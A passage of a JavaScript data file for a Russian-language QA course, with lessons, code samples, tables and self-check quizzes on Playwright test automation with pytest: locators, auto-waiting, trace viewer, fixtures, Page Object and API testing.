                  text: 'Браузеры ставятся отдельной командой: `playwright install chromium`. В CI и Docker используйте `playwright install --with-deps`, иначе не хватит системных библиотек. Версии `pytest-playwright` и пакета `playwright` должны совпадать — рассинхрон даёт неочевидные ошибки запуска. В CI ставьте браузеры до тестов и кэшируйте каталог `~/.cache/ms-playwright`: иначе каждый прогон будет качать сотни мегабайт.',
                },
              ],
            },
            {
              id: 'qa-l22-s2',
              title: 'Локаторы: как найти элемент',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Локатор — это способ сказать «найди мне этот элемент». В Playwright есть иерархия: предпочитайте ролевые локаторы, CSS-селекторы — в последнюю очередь.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Пять способов найти кнопку «Войти»',
                  code: '# 1. По роли (лучший — семантичный, устойчив к смене текста кнопки)\npage.get_by_role("button", name="Войти")\n\n# 2. По тексту (для ссылок, заголовков, простых кнопок)\npage.get_by_text("Войти")\n\n# 3. По label (для полей формы)\npage.get_by_label("Email")\n\n# 4. По placeholder\npage.get_by_placeholder("Введите email")\n\n# 5. По CSS-селектору (последний выбор)\npage.locator("button.submit-btn")',
                },
                {
                  type: 'list',
                  items: [
                    'get_by_role — по ARIA-роли: button, link, heading, textbox, checkbox. Самый устойчивый: не меняется при переименовании',
                    'get_by_label — для input, связанных с <label>',
                    'get_by_text — по видимому тексту',
                    'get_by_placeholder — по placeholder',
                    'get_by_test_id — по data-testid, если разработчики договорились добавлять',
                    'locator("css=...") — CSS/XPath, для случаев, когда ничего другого нет',
                  ],
                },
                {
                  type: 'note',
                  text: 'Если тест приходится держать на CSS-селекторе — попросите разработчиков добавить data-testid. Это не «костыль», а стандартная практика: тест-атрибуты не влияют на UI и не ломаются при рефакторинге вёрстки.',
                },
                {
                  type: 'p',
                  text: 'Playwright работает в strict mode: локатор обязан указывать ровно на один элемент. Если `get_by_role(\'button\', name=\'Сохранить\')` находит две кнопки, действие упадёт с strict mode violation, а не кликнет первую случайную. Это защита от «тест прошёл не туда»; когда элементов несколько, уточняйте через `.first`, `.last`, `.nth(i)` или сужайте область.',
                },
                {
                  type: 'code',
                  caption: 'Цепочки, фильтры и регулярные выражения',
                  lang: 'python',
                  code: 'row = page.get_by_role(\'row\').filter(has_text=\'Анна\')\nrow.get_by_role(\'button\', name=\'Удалить\').click()\n\ncard = page.get_by_test_id(\'product-card\').filter(has=page.get_by_text(\'iPhone\'))\nexpect(card).to_have_count(1)\n\npage.get_by_role(\'heading\', level=1)\npage.get_by_text(re.compile(r\'Заказ №\\d+\'))\npage.frame_locator(\'#payment\').get_by_label(\'Карта\')',
                },
                {
                  type: 'table',
                  caption: 'Уточняющие методы',
                  head: ['Метод', 'Назначение'],
                  rows: [
                    ['filter(has_text=...)', 'элемент содержит текст'],
                    ['filter(has=locator)', 'внутри есть дочерний элемент'],
                    ['filter(has_not_text=...)', 'исключить по тексту'],
                    ['nth(i) / first / last', 'выбрать один из нескольких'],
                    ['locator(...).locator(...)', 'поиск внутри найденного'],
                    ['get_by_role(name=..., exact=True)', 'точное совпадение имени'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Ролевые локаторы понимают ARIA: `get_by_role(\'checkbox\', checked=True)`, `get_by_role(\'button\', expanded=True)`. Для полей без `<label>` остаются `get_by_placeholder` и `get_by_test_id`. XPath в Playwright есть, но он хуже читается и не даёт преимуществ — используйте его только как временный мост при миграции.',
                },
              ],
            },
            {
              id: 'qa-l22-s3',
              title: 'Действия',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Основные действия',
                  code: 'page.get_by_label("Email").fill("user@example.com")     # ввод\npage.get_by_label("Password").fill("secret")\npage.get_by_role("button", name="Войти").click()         # клик\n\npage.get_by_role("checkbox").check()                     # галочка\npage.get_by_role("checkbox").uncheck()\n\npage.get_by_label("Страна").select_option("RU")          # select\npage.get_by_role("button", name="Отправить").hover()     # наведение\n\npage.keyboard.press("Enter")                             # клавиатура\npage.reload()                                            # перезагрузка',
                },
                {
                  type: 'p',
                  text: 'Каждое действие в Playwright автоматически ждёт, что элемент станет доступен: появится в DOM, станет видимым, перестанет быть disabled, окажется стабильным (не двигается). Не нужно вручную писать sleep или wait — это главное преимущество перед Selenium.',
                },
                {
                  type: 'note',
                  text: 'Не пишите time.sleep() между действиями. Это самая частая ошибка новичков. Playwright сам ждёт нужного состояния. Если тест нестабилен — используйте expect для явного ожидания конкретного состояния, а не фиксированные паузы.',
                },
                {
                  type: 'p',
                  text: 'Перед каждым действием Playwright проверяет actionability: элемент прикреплён к DOM, видим, стабилен (не двигается), получает события (не перекрыт), включён, а для ввода — редактируем. Все проверки повторяются до успеха или таймаута. Поэтому `click()` сам дождётся, пока анимация закончится и оверлей исчезнет.',
                },
                {
                  type: 'table',
                  caption: 'Проверки перед действием',
                  head: ['Проверка', 'Что означает'],
                  rows: [
                    ['attached', 'элемент есть в DOM'],
                    ['visible', 'не display:none и не zero-size'],
                    ['stable', 'не в процессе анимации/перемещения'],
                    ['receives events', 'точка клика не перекрыта другим элементом'],
                    ['enabled', 'не disabled'],
                    ['editable', 'поле доступно для ввода'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Действия с параметрами',
                  lang: 'python',
                  code: 'page.get_by_role(\'button\', name=\'Купить\').click(button=\'right\', modifiers=[\'Shift\'])\npage.get_by_label(\'Поиск\').press_sequentially(\'playwright\', delay=50)\npage.get_by_label(\'Страна\').select_option(label=\'Россия\')\npage.get_by_label(\'Файл\').set_input_files(\'report.pdf\')\npage.get_by_test_id(\'card\').drag_to(page.get_by_test_id(\'cart\'))\npage.keyboard.press(\'Control+A\')',
                },
                {
                  type: 'note',
                  text: '`force=True` отключает проверки actionability и часто маскирует реальную проблему: элемент перекрыт, но тест зелёный. Используйте force только для намеренно «некликабельных» элементов. `no_wait_after` устарел — не тащите его из старых примеров. Если действие стабильно перекрыто — это баг вёрстки, и тест должен падать, а не обходить препятствие.',
                },
              ],
            },
            {
              id: 'qa-l22-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Каким локатором лучше всего искать кнопку «Сохранить»?',
                options: [
                  { id: 'a', text: 'locator("button.save-btn")' },
                  { id: 'b', text: 'get_by_role("button", name="Сохранить")' },
                  { id: 'c', text: 'locator("xpath=//button[text()=\'Сохранить\']")' },
                  { id: 'd', text: 'locator(".btn.btn-primary")' },
                ],
                correct: ['b'],
                explanation:
                  'get_by_role — семантичный локатор: остаётся стабильным при смене класса, вёрстки, обёртки. Если кнопку переименуют — тест сломается, но это и есть сигнал, что изменился UX. CSS и XPath хрупкие: рефакторинг вёрстки их ломает.',
              },
            },
            {
              id: 'qa-l22-s5',
              title: 'Проверь себя: локаторы',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте локатор и когда его использовать',
                pairs: [
                  { left: 'get_by_role("button", name="Войти")', right: 'Кнопки, ссылки, заголовки — семантика' },
                  { left: 'get_by_label("Email")', right: 'Поля формы, связанные с <label>' },
                  { left: 'get_by_placeholder("Введите email")', right: 'Поля с placeholder (когда label нет)' },
                  { left: 'get_by_test_id("submit")', right: 'data-testid, если договорились с разработчиками' },
                ],
                explanation:
                  'Роль — для кнопок и ссылок. Label — для полей формы. Placeholder — запасной для input. test_id — когда ничего семантичного нет. CSS/XPath — в последнюю очередь, они самые хрупкие.',
              },
            },
          ],
        },
        {
          id: 'qa-l23',
          title: 'Playwright: ожидания и отладка',
          minutes: 25,
          steps: [
            {
              id: 'qa-l23-s1',
              title: 'Auto-waiting и expect',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'expect в Playwright — это не assert. Он перепроверяет условие, пока оно не выполнится или не истечёт таймаут. Это называется «assertion retry» или «auto-waiting».',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Проверки, которые умеют ждать',
                  code: 'expect(page.get_by_text("Добро пожаловать")).to_be_visible()\nexpect(page.get_by_role("button")).to_be_enabled()\nexpect(page.get_by_label("Email")).to_have_value("user@example.com")\nexpect(page.get_by_role("alert")).to_have_text("Ошибка")\nexpect(page).to_have_url("/dashboard")\nexpect(page.locator("li")).to_have_count(3)\n\n# Отключить auto-waiting (только если точно знаете, зачем)\nexpect(page.get_by_text("x")).to_be_visible(timeout=100)',
                },
                {
                  type: 'list',
                  items: [
                    'expect перепроверяет, а не падает сразу — это ключевое',
                    'По умолчанию timeout 5 сек, задаётся в pytest.ini или в expect',
                    'Если нужно проверить, что элемента НЕТ — to_have_count(0) или not_to_be_visible',
                    'Не путайте to_have_text (весь текст) и to_contain_text (содержит подстроку)',
                  ],
                },
                {
                  type: 'p',
                  text: '`expect` опрашивает состояние, пока условие не станет истинным или не истечёт таймаут; проверка выполняется заново, а не один раз. Поэтому `expect(locator).to_have_text(...)` переживает задержку рендера, а обычный `assert locator.inner_text() == ...` — нет: он прочитает текст один раз и упадёт.',
                },
                {
                  type: 'table',
                  caption: 'Основные матчеры',
                  head: ['Матчер', 'Проверяет'],
                  rows: [
                    ['to_be_visible / to_be_hidden', 'видимость'],
                    ['to_be_attached', 'наличие в DOM'],
                    ['to_have_text / to_contain_text', 'точный текст / подстроку'],
                    ['to_have_value', 'значение input'],
                    ['to_have_count', 'количество элементов'],
                    ['to_have_attribute / to_have_class', 'атрибут / класс'],
                    ['to_have_css', 'вычисленный CSS-свойство'],
                    ['to_be_enabled / to_be_editable / to_be_checked', 'состояние'],
                    ['to_have_url', 'URL страницы'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Soft-проверки и отрицание',
                  lang: 'python',
                  code: 'expect.soft(page.get_by_role(\'heading\')).to_have_text(\'Заказы\')\nexpect.soft(page.get_by_role(\'row\')).to_have_count(3)\n# тест продолжит работу и соберёт все soft-падения\n\nexpect(page.get_by_role(\'alert\')).not_to_be_visible()\nexpect(page.get_by_label(\'Email\')).to_have_value(re.compile(r\'@example\\.com$\'))',
                },
                {
                  type: 'p',
                  text: 'Таймаут `expect` задаётся глобально через `expect.set_options(timeout=10_000)` или локально аргументом. Не увеличивайте его «на всякий случай»: долгий таймаут превращает реальную ошибку в медленный прогон. Если состояние не наступает за 5 секунд, чаще всего проблема в приложении или в неверном локаторе.',
                },
              ],
            },
            {
              id: 'qa-l23-s2',
              title: 'Ожидания, которые НЕ надо писать',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'В Playwright почти всегда достаточно expect. Явные wait_* нужны в редких случаях: когда вы работаете с сетью или с чем-то, чего expect не покрывает.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Что не надо писать',
                  code: '# ПЛОХО: фиксированная пауза\npage.get_by_role("button").click()\ntime.sleep(2)  # ← не надо\n\n# ХОРОШО: ждём появления элемента\nexpect(page.get_by_text("Заказ оформлен")).to_be_visible()',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Когда wait оправдан',
                  code: '# Ждём сетевой ответ (не покрывается expect)\nwith page.expect_response("**/api/orders") as resp_info:\n    page.get_by_role("button", name="Оформить").click()\nresponse = resp_info.value\nassert response.status == 201\n\n# Ждём событие (например, скачивание файла)\nwith page.expect_download() as download_info:\n    page.get_by_role("link", name="Скачать").click()',
                },
                {
                  type: 'p',
                  text: '`time.sleep` не просто замедляет тест — он не гарантирует нужное состояние. За 2 секунды сеть может ответить быстрее или медленнее, и тест всё равно упадёт. В Playwright ожидание выражается либо через `expect` (состояние UI), либо через `expect_event` (сеть, скачивание, диалог), либо через `wait_for_*`, когда событие нельзя выразить иначе.',
                },
                {
                  type: 'table',
                  caption: 'Что ждём → чем',
                  head: ['Ситуация', 'Инструмент'],
                  rows: [
                    ['элемент появился/исчез', 'expect(...).to_be_visible() / to_have_count(0)'],
                    ['навигация завершилась', 'expect(page).to_have_url(...)'],
                    ['ответ API', 'page.expect_response(predicate)'],
                    ['запрос ушёл', 'page.expect_request(predicate)'],
                    ['скачивание файла', 'page.expect_download()'],
                    ['диалог confirm/alert', 'page.expect_dialog()'],
                    ['загрузка страницы', 'page.wait_for_load_state(\'load\'|\'domcontentloaded\')'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Ожидание ответа с проверкой предиката',
                  lang: 'python',
                  code: 'with page.expect_response(\n    lambda r: r.url.endswith(\'/api/orders\') and r.request.method == \'POST\'\n) as info:\n    page.get_by_role(\'button\', name=\'Оформить\').click()\n\nresponse = info.value\nexpect(response).to_be_ok()\nassert response.json()[\'status\'] == \'created\'',
                },
                {
                  type: 'p',
                  text: '`wait_for_load_state(\'networkidle\')` считается антипаттерном: на страницах с опросами, вебсокетами и аналитикой сеть не «затихает» никогда, и тест висит до таймаута. Ждите конкретный элемент или конкретный ответ — это и быстрее, и стабильнее. Аналогично `page.wait_for_timeout` оставьте только для воспроизведения редкого бага вручную.',
                },
              ],
            },
            {
              id: 'qa-l23-s3',
              title: 'Trace viewer: запись и разбор падений',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Главное преимущество Playwright перед Selenium — trace viewer. Это запись теста, по которой можно «отмотать» любой момент: увидеть, что было на экране, что происходило в DOM, какие были сетевые запросы и логи консоли.',
                },
                {
                  type: 'code',
                  lang: 'bash',
                  caption: 'Включить trace для всех тестов',
                  code: '# pytest.ini\n[pytest]\naddopts = --tracing=retain-on-failure',
                },
                {
                  type: 'code',
                  lang: 'bash',
                  caption: 'Открыть trace после падения',
                  code: '# после падения pytest оставит trace.zip в test-results/\nplaywright show-trace test-results/xxx/trace.zip',
                },
                {
                  type: 'list',
                  items: [
                    'retain-on-failure — пишется всегда, сохраняется только для упавших (оптимально)',
                    'on — пишется всегда (медленнее, больше диска)',
                    'off — не пишется',
                    'trace viewer показывает: скриншоты по шагам, DOM-снимки, сеть, консоль, время',
                  ],
                },
                {
                  type: 'note',
                  text: 'В CI trace — критичен: локально можно посмотреть глазами, а на CI — только по записи. Настройте retain-on-failure и загружайте trace.zip как артефакт. Это ускоряет разбор падений в разы.',
                },
                {
                  type: 'p',
                  text: 'Trace — это архив `trace.zip` с DOM-снимками, сетевыми запросами, консолью, скриншотами и таймлайном. В отличие от видео, он позволяет инспектировать DOM на каждом шаге и видеть, какой локатор не нашёлся. Для CI это главный инструмент разбора: локально можно посмотреть глазами, в CI — только артефакт. Полную запись включайте редко: `--tracing=on` замедляет прогон на десятки процентов и быстро занимает диск, поэтому в CI достаточно `retain-on-failure` с retention-политикой на артефакты.',
                },
                {
                  type: 'code',
                  caption: 'Артефакты падений',
                  lang: 'bash',
                  code: 'pytest --tracing=retain-on-failure\npytest --video=retain-on-failure\npytest --screenshot=only-on-failure\n\nplaywright show-trace test-results/.../trace.zip\n# либо открыть https://trace.playwright.dev и загрузить zip',
                },
                {
                  type: 'p',
                  text: 'Трассировку можно включать программно, когда нужен только фрагмент: `context.tracing.start(screenshots=True, snapshots=True, sources=True)`, затем `stop(path=\'trace.zip\')` в teardown. Это дешевле, чем писать трейс всего прогона, и удобно для одного подозрительного теста.',
                },
                {
                  type: 'table',
                  caption: 'Инструменты отладки',
                  head: ['Инструмент', 'Когда использовать'],
                  rows: [
                    ['--headed --slowmo', 'посмотреть, что происходит вживую'],
                    ['PWDEBUG=1', 'инспектор Playwright с паузой'],
                    ['page.pause()', 'остановиться в конкретном месте'],
                    ['trace viewer', 'разбор падения по шагам, DOM и сети'],
                    ['video', 'показать поведение коллеге/заказчику'],
                    ['playwright codegen', 'записать действия в код'],
                  ],
                },
              ],
            },
            {
              id: 'qa-l23-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Что из перечисленного — плохая практика в Playwright?',
                options: [
                  { id: 'a', text: 'time.sleep(2) между действиями' },
                  { id: 'b', text: 'expect(...).to_be_visible() для проверки появления элемента' },
                  { id: 'c', text: 'Фиксированная пауза в 5 секунд «на всякий случай»' },
                  { id: 'd', text: 'expect(page).to_have_url(...) для проверки навигации' },
                ],
                correct: ['a', 'c'],
                explanation:
                  'Фиксированные паузы — антипаттерн: тест становится медленным и всё равно нестабильным. expect умеет ждать и падает сразу, как только состояние достигнуто или истёк таймаут.',
              },
            },
            {
              id: 'qa-l23-s5',
              title: 'Проверь себя: методы expect',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте метод expect и что он проверяет',
                pairs: [
                  { left: 'to_be_visible()', right: 'Элемент отображается на странице' },
                  { left: 'to_have_text("Готово")', right: 'Текст элемента точно совпадает' },
                  { left: 'to_have_url("/dashboard")', right: 'URL страницы соответствует ожиданию' },
                  { left: 'to_have_count(3)', right: 'Количество элементов в списке равно 3' },
                ],
                explanation:
                  'to_be_visible — видимость. to_have_text — точный текст (to_contain_text — подстрока). to_have_url — навигация. to_have_count — количество. Все четыре — стандарт Playwright для проверок с auto-waiting.',
              },
            },
          ],
        },
        {
          id: 'qa-l24',
          title: 'Playwright + pytest: фикстуры и Page Object',
          minutes: 30,
          steps: [
            {
              id: 'qa-l24-s1',
              title: 'Фикстуры браузера',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Плагин pytest-playwright даёт готовые фикстуры. Их можно переопределять в conftest.py, чтобы задать base_url, viewport, headless-режим, авторизацию.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'conftest.py',
                  code: 'import pytest\nfrom playwright.sync_api import Page\n\n@pytest.fixture(scope="session")\ndef browser_context_args(browser_context_args):\n    return {\n        **browser_context_args,\n        "base_url": "https://staging.example.com",\n        "viewport": {"width": 1440, "height": 900},\n    }\n\n@pytest.fixture\ndef logged_in_page(page: Page) -> Page:\n    page.goto("/login")\n    page.get_by_label("Email").fill("test@example.com")\n    page.get_by_label("Password").fill("secret")\n    page.get_by_role("button", name="Войти").click()\n    expect(page).to_have_url("/dashboard")\n    return page',
                },
                {
                  type: 'p',
                  text: 'base_url в browser_context_args позволяет писать page.goto("/login") вместо полного URL. Это упрощает переключение между staging и локальным окружением — через переменную окружения.',
                },
                {
                  type: 'p',
                  text: 'Фикстуры плагина образуют цепочку: `browser_type` → `browser` → `context` → `page`. `browser` живёт всю сессию, `context` и `page` — один тест. Именно контекст изолирует куки, localStorage и кэш, поэтому тесты не видят состояние друг друга. Переопределять настройки нужно на уровне контекста, а не страницы.',
                },
                {
                  type: 'mermaid',
                  caption: 'Иерархия фикстур',
                  code: 'graph TD\n  BT[browser_type: session] --> B[browser: session]\n  B --> C[context: function]\n  C --> P[page: function]\n  C --> S[storage_state и куки]\n  P --> T[тест]',
                },
                {
                  type: 'code',
                  caption: 'Переопределение контекста и авторизация через storage_state',
                  lang: 'python',
                  code: '@pytest.fixture(scope=\'session\')\ndef browser_context_args(browser_context_args):\n    return {\n        **browser_context_args,\n        \'base_url\': \'https://staging.example.com\',\n        \'viewport\': {\'width\': 1440, \'height\': 900},\n        \'locale\': \'ru-RU\',\n    }\n\n@pytest.fixture(scope=\'session\')\ndef auth_state(browser):\n    ctx = browser.new_context(base_url=\'https://staging.example.com\')\n    page = ctx.new_page()\n    page.goto(\'/login\')\n    # ... логин ...\n    state = ctx.storage_state()\n    ctx.close()\n    return state',
                },
                {
                  type: 'p',
                  text: '`storage_state` экономит время: авторизуйтесь один раз за сессию, сохраните куки и localStorage в JSON, а тестам передавайте `storage_state=...` в `browser_context_args`. Не переиспользуйте один `page` между тестами — это скрывает зависимости и ломает параллель. Если нужен общий контекст, делайте это осознанно и документируйте.',
                },
              ],
            },
            {
              id: 'qa-l24-s2',
              title: 'Page Object в Playwright',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Page Object — класс, который инкапсулирует работу со страницей: локаторы и методы. Тест не знает про селекторы; он говорит «залогинься» или «оформи заказ». При изменении вёрстки правится один класс, а не 20 тестов.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'pages/login_page.py',
                  code: 'from playwright.sync_api import Page, expect\n\nclass LoginPage:\n    def __init__(self, page: Page):\n        self.page = page\n        self.email = page.get_by_label("Email")\n        self.password = page.get_by_label("Password")\n        self.submit = page.get_by_role("button", name="Войти")\n        self.error = page.get_by_role("alert")\n\n    def open(self):\n        self.page.goto("/login")\n        return self\n\n    def login(self, email: str, password: str):\n        self.email.fill(email)\n        self.password.fill(password)\n        self.submit.click()\n        return self\n\n    def expect_error(self, text: str):\n        expect(self.error).to_have_text(text)\n        return self',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'tests/test_login.py',
                  code: 'from pages.login_page import LoginPage\n\ndef test_login_success(logged_in_page):\n    expect(logged_in_page.get_by_role("heading", name="Добро пожаловать")).to_be_visible()\n\ndef test_login_wrong_password(page):\n    LoginPage(page).open().login("test@example.com", "wrong").expect_error("Неверный пароль")',
                },
                {
                  type: 'list',
                  items: [
                    'Методы Page Object возвращают self — можно строить цепочки',
                    'expect_* методы внутри класса — тест остаётся читаемым',
                    'Локаторы — в __init__, а не в каждом методе: одно место для правки',
                    'Page Object не знает, какой тест его использует — тест и страница разделены',
                  ],
                },
                {
                  type: 'p',
                  text: 'В Playwright локатор — это не найденный элемент, а описание поиска; он переразрешается при каждом действии. Поэтому «stale element» из Selenium здесь не проблема, и локаторы можно спокойно хранить в `__init__`: после перерисовки страницы тот же `self.submit` найдётся заново. Это упрощает Page Object по сравнению с Selenium.',
                },
                {
                  type: 'code',
                  caption: 'Базовый класс и компонент',
                  lang: 'python',
                  code: 'class BasePage:\n    def __init__(self, page: Page):\n        self.page = page\n\n    def open(self, path: str = \'/\'):\n        self.page.goto(path)\n        return self\n\nclass Header(BasePage):\n    @property\n    def cart_badge(self):\n        return self.page.get_by_test_id(\'cart-badge\')\n\nclass CartPage(BasePage):\n    def __init__(self, page: Page):\n        super().__init__(page)\n        self.header = Header(page)\n        self.items = page.get_by_test_id(\'cart-item\')',
                },
                {
                  type: 'list',
                  items: [
                    'методы-действия возвращают self — читаемая цепочка вызовов',
                    'expect_* методы инкапсулируют проверки, но не заменяют итоговый assert теста',
                    'локаторы держите в одном месте: при редизайне правится один класс',
                    'композиция лучше наследования: Header, CartWidget как отдельные объекты',
                    'не добавляйте в Page Object ожидание «всей страницы» — ждите конкретный элемент',
                  ],
                },
                {
                  type: 'p',
                  text: 'Page Object не должен знать, какой тест его вызвал, и не должен содержать данных теста. Если метод `login()` жёстко зашивает email и пароль — это уже не страница, а сценарий. Передавайте данные аргументами, а значения по умолчанию держите в фабрике тестовых данных.',
                },
              ],
            },
            {
              id: 'qa-l24-s3',
              title: 'Что не должно попасть в Page Object',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Page Object — тонкая обёртка над страницей, а не «божественный объект». Несколько правил, чтобы он не превратился в помойку.',
                },
                {
                  type: 'list',
                  items: [
                    'Бизнес-логика (расчёт скидки, генерация данных) — в helper-модулях, не в Page Object',
                    'Проверки уровня «весь сценарий прошёл» — в тесте, а не в Page Object',
                    'Управление браузером (открытие/закрытие, viewport) — в фикстурах',
                    'Работа с БД, API — в отдельных хелперах: Page Object отвечает только за UI',
                    'Один класс — одна страница или один логический блок (LoginPage, CartPage, CheckoutPage)',
                  ],
                },
                {
                  type: 'note',
                  text: 'Если Page Object разрастается до 500 строк — это сигнал, что страница слишком большая или в класс просочилась бизнес-логика. Разделяйте на компоненты: HeaderComponent, CartWidget, CheckoutForm.',
                },
                {
                  type: 'p',
                  text: 'Разделение слоёв — главный способ не превратить Page Object в свалку. Тест описывает сценарий и проверки, Page Object — взаимодействие со страницей, API-клиент — HTTP, фабрики — данные, фикстуры — жизненный цикл. Каждый слой меняется по своей причине, и это видно по диффу. Проверка границ простая: если для изменения одной проверки приходится править три слоя, слои разделены неверно. Каждый слой должен иметь одну причину для изменения.',
                },
                {
                  type: 'mermaid',
                  caption: 'Слои фреймворка',
                  code: 'graph TD\n  T[tests: сценарий и проверки] --> P[pages и components: UI]\n  T --> A[api: HTTP-клиент]\n  P --> F[fixtures: браузер, контекст]\n  A --> F\n  T --> D[data: фабрики и файлы]\n  F --> C[config: base_url, таймауты]',
                },
                {
                  type: 'table',
                  caption: 'Границы ответственности',
                  head: ['Код', 'Где живёт', 'Чего не делает'],
                  rows: [
                    ['локаторы и клики', 'Page Object', 'не считает бизнес-правила'],
                    ['итоговые проверки сценария', 'тест', 'не ищет элементы напрямую'],
                    ['HTTP-запросы', 'API-клиент', 'не управляет браузером'],
                    ['открытие/закрытие браузера', 'фикстура', 'не содержит тестовых данных'],
                    ['генерация пользователей и заказов', 'фабрика', 'не делает ассертов'],
                  ],
                },
                {
                  type: 'list',
                  items: [
                    'класс больше 200–300 строк — сигнал разделить на компоненты',
                    'появились расчёты скидок, налогов, статусов — это бизнес-логика, ей место в unit-тестах',
                    'метод называется test_* внутри Page Object — проверка попала не туда',
                    'Page Object импортирует requests или БД — смешаны слои',
                    'один класс обслуживает пять разных страниц — разделите по URL/компоненту',
                  ],
                },
              ],
            },
            {
              id: 'qa-l24-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Что НЕ должно находиться в Page Object?',
                options: [
                  { id: 'a', text: 'Локаторы элементов страницы' },
                  { id: 'b', text: 'Методы вроде login(email, password)' },
                  { id: 'c', text: 'Расчёт итоговой суммы заказа со скидкой' },
                  { id: 'd', text: 'Метод expect_error(text) для проверки сообщения' },
                ],
                correct: ['c'],
                explanation:
                  'Расчёт суммы — бизнес-логика. Она тестируется юнит-тестами на бэкенде и не должна зависеть от UI. Page Object — только про работу со страницей: найти, кликнуть, проверить отображение.',
              },
            },
            {
              id: 'qa-l24-s5',
              title: 'Проверь себя: где что место',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте элемент и место, где он должен находиться',
                pairs: [
                  { left: 'Локатор кнопки «Войти»', right: 'Page Object (LoginPage)' },
                  { left: 'Проверка «весь сценарий прошёл»', right: 'Тест' },
                  { left: 'Открытие браузера и viewport', right: 'Фикстура pytest' },
                  { left: 'Расчёт скидки 10% для VIP', right: 'Unit-тест на бэкенде' },
                ],
                explanation:
                  'Локаторы — в Page Object. Итоговые проверки — в тесте. Управление браузером — в фикстуре. Бизнес-логика — в юнит-тестах. Так каждый слой отвечает за своё, а тесты остаются читаемыми и поддерживаемыми.',
              },
            },
          ],
        },
      ],
    },

    // ─────────────────────────────────────────────
    // m3 — Playwright API и CI (было qa-m8)
    // ─────────────────────────────────────────────
    {
      id: 'qa-a-m3',
      title: 'Playwright: API, сеть, CI',
      lessons: [
        {
          id: 'qa-l25',
          title: 'Playwright как API-клиент',
          minutes: 25,
          steps: [
            {
              id: 'qa-l25-s1',
              title: 'Зачем API-тесты в Playwright',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Playwright умеет не только браузер, но и HTTP-запросы. Встроенный APIRequestContext заменяет requests + сессии, но даёт то, чего нет в requests: единый контекст с браузером, куки, авторизацию и лаконичный синтаксис.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Базовый API-тест',
                  code: 'from playwright.sync_api import Playwright, expect\n\ndef test_get_user(playwright: Playwright):\n    api = playwright.request.new_context(\n        base_url="https://api.example.com",\n        extra_http_headers={"Authorization": "Bearer token"},\n    )\n    response = api.get("/users/1")\n    expect(response).to_be_ok()\n    body = response.json()\n    assert body["id"] == 1\n    api.dispose()',
                },
                {
                  type: 'list',
                  items: [
                    'new_context() — отдельный «браузер» для запросов: свои куки, заголовки, авторизация',
                    'base_url — тот же, что для UI, не надо писать полный URL в каждом тесте',
                    'dispose() — освобождает ресурсы. Забыть — утечка соединений',
                    'response.to_be_ok() — это expect, а не assert: проверяет статус 2xx и умеет ждать',
                  ],
                },
                {
                  type: 'note',
                  text: 'Для чистых API-тестов Playwright может показаться избыточным — requests проще. Но когда у вас есть и UI-, и API-тесты в одном фреймворке, единый инструмент экономит много сил: одна фикстура, одна авторизация, один CI.',
                },
                {
                  type: 'p',
                  text: '`APIRequestContext` — это не «requests внутри Playwright», а отдельный HTTP-клиент со своим состоянием: куки, заголовки, base_url, прокси, TLS. Контекст можно создать на весь прогон (быстро, но общие куки) или на тест (изолированно). В отличие от `requests.Session`, он умеет делиться куками с браузерным контекстом и хранить `storage_state`.',
                },
                {
                  type: 'code',
                  caption: 'Параметры контекста и работа с ответом',
                  lang: 'python',
                  code: 'api = playwright.request.new_context(\n    base_url=\'https://api.example.com\',\n    extra_http_headers={\'X-Client\': \'qa\'},\n    timeout=10_000,\n    ignore_https_errors=True,\n)\nr = api.post(\'/auth/login\', data={\'email\': \'a@b.c\', \'password\': \'x\'})\nexpect(r).to_be_ok()\ntoken = r.json()[\'token\']\napi.dispose()',
                },
                {
                  type: 'table',
                  caption: 'Что важно в APIRequestContext',
                  head: ['Возможность', 'Смысл'],
                  rows: [
                    ['base_url', 'относительные пути в каждом запросе'],
                    ['extra_http_headers', 'общие заголовки, включая авторизацию'],
                    ['storage_state', 'куки и localStorage из браузера или файла'],
                    ['ignore_https_errors', 'самоподписанные сертификаты на стендах'],
                    ['response.status / .json() / .text()', 'разбор ответа'],
                    ['expect(response).to_be_ok()', 'проверка 2xx с ожиданием'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Всегда закрывайте контекст: `dispose()` в teardown или `yield` в фикстуре. Забытый контекст держит соединения и файлы, а в длинном прогоне это приводит к утечке дескрипторов. Для одного-двух запросов удобнее фикстура `request`, которая живёт на уровне теста и закрывается автоматически.',
                },
              ],
            },
            {
              id: 'qa-l25-s2',
              title: 'Смешанные сценарии: UI + API',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Главная сила Playwright — комбинировать. Например, авторизоваться через API (быстро), а проверить UI (визуально). Или создать заказ через API, а в UI проверить, что он отображается. Это резко ускоряет тесты.',
                },
                {
                  type: 'code',
                  lang: 'python',
